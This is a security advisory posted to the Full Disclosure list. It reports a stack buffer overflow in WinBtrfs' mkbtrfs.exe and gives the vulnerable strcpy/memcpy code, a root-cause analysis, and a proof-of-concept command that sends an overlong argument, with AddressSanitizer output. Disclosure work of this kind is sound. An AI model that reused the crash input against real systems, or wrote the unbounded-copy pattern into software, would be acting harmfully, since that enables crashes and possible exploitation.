---
title: WinBtrfs — Stack-Based Buffer Overflow in mkbtrfs.exe
url: https://seclists.org/fulldisclosure/2026/Dec/91
source: Full Disclosure
date: 2026-12-29
fetch_date: 2026-12-30T08:53:26.486852
---

# WinBtrfs — Stack-Based Buffer Overflow in mkbtrfs.exe

[![](/shared/images/nst-icons.svg#menu)](#menu)
![](/shared/images/nst-icons.svg#close)
[![Home page logo](/images/sitelogo.png)](/)

[Nmap.org](https://nmap.org/)
[Npcap.com](https://npcap.com/)
[Seclists.org](https://seclists.org/)
[Sectools.org](https://sectools.org)
[Insecure.org](https://insecure.org/)

![](/shared/images/nst-icons.svg#search)

[![fulldisclosure logo](/images/fulldisclosure-logo.png)](/fulldisclosure/)

## [Full Disclosure](/fulldisclosure/) mailing list archives

[![Previous](/images/left-icon-16x16.png)](90)
[By Date](date.html#91)
[![Next](/images/right-icon-16x16.png)](92)

[![Previous](/images/left-icon-16x16.png)](90)
[By Thread](index.html#91)
[![Next](/images/right-icon-16x16.png)](92)

![](/shared/images/nst-icons.svg#search)

# WinBtrfs — Stack-Based Buffer Overflow in mkbtrfs.exe

---

*From*: Ron E <ronaldjedgerson () gmail com>
*Date*: Mon, 28 Dec 2026 23:16:25 -0500

---

```
*Description*

A stack-based buffer overflow vulnerability was discovered in the WinBtrfs
filesystem formatting utility, mkbtrfs.exe, due to insufficient bounds
checking during command-line argument processing.

The application copies user-controlled input into a fixed-size
stack-allocated buffer without validating the length of the supplied input
against the destination buffer's capacity. This results in an out-of-bounds
memory write and abnormal termination of the instrumented application.

*Vulnerable Source Code*
Source file: src/mkbtrfs/mkbtrfs.c
Function: main()
Affected lines: 103–111
char cmd[255], *colon;

colon = strstr(argv[i], ":");

if (colon) {
    memcpy(cmd, argv[i] + 1, colon - argv[i] - 1);
    cmd[colon - argv[i] - 1] = 0;
} else
    strcpy(cmd, argv[i] + 1);

The application fails to enforce the destination buffer's capacity before
performing memory-copy operations.

*Root Cause Analysis*
The root cause is improper bounds checking during command-line argument
processing.

The affected implementation contains three unsafe operations:
* Line 108: Memory copying using memcpy() without destination capacity
validation.
* Line 109: Null-terminator assignment without destination index validation.
* Line 111: Unbounded string copying using strcpy().
These operations occur before the application determines whether the
supplied command-line option is valid.

The strcpy() operation was dynamically confirmed to cause a stack-based
buffer overflow. The remaining bounds-checking deficiencies were identified
through manual source code analysis.

*Proof-of-Concept Validation*
ARG="/$(printf 'A%.0s' {1..260})"
prlctl exec "Windows 11" cmd /c 'C:\btrfs\build-win\mkbtrfs-asan-x86.exe'
"$ARG" 2>&1

=================================================================
==4328==ERROR: AddressSanitizer: stack-buffer-overflow
WRITE of size 261

#1 in main C:\btrfs\src\mkbtrfs\mkbtrfs.c:111

Address 0x004ff31f is located in stack of thread T0
at offset 271 in frame

#0 in main C:\btrfs\src\mkbtrfs\mkbtrfs.c:81

This frame has 9 object(s):
    [16, 271) 'cmd'

SUMMARY: AddressSanitizer: stack-buffer-overflow
C:\btrfs\src\mkbtrfs\mkbtrfs.c:111 in main

Ron Edgerson
Vulnerability Researcher & Exploit Developer

CVE Research | Binary Exploitation | Application & Systems Security
Responsible Disclosure • Proof-of-Concept Development

🌐 https://github.com/ob1sec
🔗 https://www.linkedin.com/in/ronedgerson1
<https://linkedin.com/in/yourhandle>
_______________________________________________
Sent through the Full Disclosure mailing list
https://nmap.org/mailman/listinfo/fulldisclosure
Web Archives & RSS: https://seclists.org/fulldisclosure/
```

---

[![Previous](/images/left-icon-16x16.png)](90)
[By Date](date.html#91)
[![Next](/images/right-icon-16x16.png)](92)

[![Previous](/images/left-icon-16x16.png)](90)
[By Thread](index.html#91)
[![Next](/images/right-icon-16x16.png)](92)

### Current thread:

* **WinBtrfs — Stack-Based Buffer Overflow in mkbtrfs.exe** *Ron E (Dec 29)*

![](/shared/images/nst-icons.svg#search)

## [Nmap Security Scanner](https://nmap.org/)

* [Ref Guide](https://nmap.org/book/man.html)* [Install Guide](https://nmap.org/book/install.html)* [Docs](https://nmap.org/docs.html)* [Download](https://nmap.org/download.html)* [Nmap OEM](https://nmap.org/oem/)

## [Npcap packet capture](https://npcap.com/)

* [User's Guide](https://npcap.com/guide/)* [API docs](https://npcap.com/guide/npcap-devguide.html#npcap-api)* [Download](https://npcap.com/#download)* [Npcap OEM](https://npcap.com/oem/)

## [Security Lists](https://seclists.org/)

* [Nmap Announce](https://seclists.org/nmap-announce/)* [Nmap Dev](https://seclists.org/nmap-dev/)* [Full Disclosure](https://seclists.org/fulldisclosure/)* [Open Source Security](https://seclists.org/oss-sec/)* [BreachExchange](https://seclists.org/dataloss/)

## [Security Tools](https://sectools.org)

* [Vuln scanners](https://sectools.org/tag/vuln-scanners/)* [Password audit](https://sectools.org/tag/pass-audit/)* [Web scanners](https://sectools.org/tag/web-scanners/)* [Wireless](https://sectools.org/tag/wireless/)* [Exploitation](https://sectools.org/tag/sploits/)

## [About](https://insecure.org/)

* [About/Contact](https://insecure.org/fyodor/)* [Privacy](https://insecure.org/privacy.html)* [Advertising](https://insecure.org/advertising.html)* [Nmap Public Source License](https://nmap.org/npsl/)

[![](/shared/images/nst-icons.svg#twitter)](https://twitter.com/nmap "Visit us on Twitter")
[![](/shared/images/nst-icons.svg#facebook)](https://facebook.com/nmap "Visit us on Facebook")
[![](/shared/images/nst-icons.svg#github)](https://github.com/nmap/ "Visit us on Github")
[![](/shared/images/nst-icons.svg#reddit)](https://reddit.com/r/nmap/ "Discuss Nmap on Reddit")